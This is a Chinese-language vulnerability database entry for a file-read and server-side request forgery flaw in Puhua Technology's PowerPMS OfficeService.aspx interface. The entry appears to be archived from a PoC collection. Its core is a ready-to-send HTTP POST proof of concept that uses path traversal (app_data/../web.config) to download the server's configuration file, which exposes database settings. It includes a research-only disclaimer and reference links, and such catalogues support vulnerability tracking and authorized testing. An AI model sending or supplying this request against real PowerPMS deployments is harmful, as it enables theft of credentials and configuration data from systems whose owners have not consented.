---
title: 普华科技 PowerPMS /PowerPlat/FormXml/DocFile/OfficeService.aspx 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取,服务器端请求伪造,HW-2023
vendor: ''
product: 普华科技PowerPMS
published: '2025-10-15'
poc: Public
language: http
source: https://gobysec.net/updates#PowerPMS
biupoc_url: https://poc.biu.life/ti/rbDdh55hIBPp0DSIizgJN_qBTqIWoGi5iePnql2Vq6THyhhJZYuYlDD_3Yq0vfUnxM1XnObVMNyxkJO2PUIj0_KvNMcqyG2ApkMINuTs5h5sGUubqDFVVRY52RnCXCfY_lC4nJvynJhOepg
references:
- https://www.gm7.org/archives/100583
- https://mrxn.net/jswz/powerpms-FormXml-DocFile-OfficeService-SSRF.html
- https://cn-sec.com/archives/5231130.html
- https://mrxn.net/jswz/powerplat-FormXml-DocFile-OfficeService-sqli.html
- https://cn-sec.com/archives/4557145.html
- https://wy876.github.io/SecAlerts/
---

# 普华科技 PowerPMS /PowerPlat/FormXml/DocFile/OfficeService.aspx 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rbDdh55hIBPp0DSIizgJN_qBTqIWoGi5iePnql2Vq6THyhhJZYuYlDD_3Yq0vfUnxM1XnObVMNyxkJO2PUIj0_KvNMcqyG2ApkMINuTs5h5sGUubqDFVVRY52RnCXCfY_lC4nJvynJhOepg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取,服务器端请求伪造,HW-2023
- **影响产品**：普华科技PowerPMS
- **收录日期**：2025-10-15
- **PoC 状态**：Public

## 描述

普华科技主要为石油化工、电力、水利、冶金、公路、港口、轨道交通、城市开发、房地产、生态环保等诸多行业提供项目管理咨询与信息化服务。该公司的PowPMS系统OfficeService.aspx 接口存在文件读取漏洞和服务端请求伪造漏洞，攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件以及访问内网服务等等，导致网站处于极度不安全状态。

## PoC

```http
POST /PowerPlat/FormXml/DocFile/OfficeService.aspx HTTP/1.1
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 45
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/13.0.1 Safari/605.1.15

action=download&WEBURL=app_data/../web.config
```

独立文件：[`pocs/2025/2025_普华科技-powerpms-powerplat-formxml-docfile-officeservice-aspx-文件读取漏洞.http`](../../pocs/2025/2025_普华科技-powerpms-powerplat-formxml-docfile-officeservice-aspx-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#PowerPMS
- https://www.gm7.org/archives/100583
- https://mrxn.net/jswz/powerpms-FormXml-DocFile-OfficeService-SSRF.html
- https://cn-sec.com/archives/5231130.html
- https://mrxn.net/jswz/powerplat-FormXml-DocFile-OfficeService-sqli.html
- https://cn-sec.com/archives/4557145.html
- https://wy876.github.io/SecAlerts/
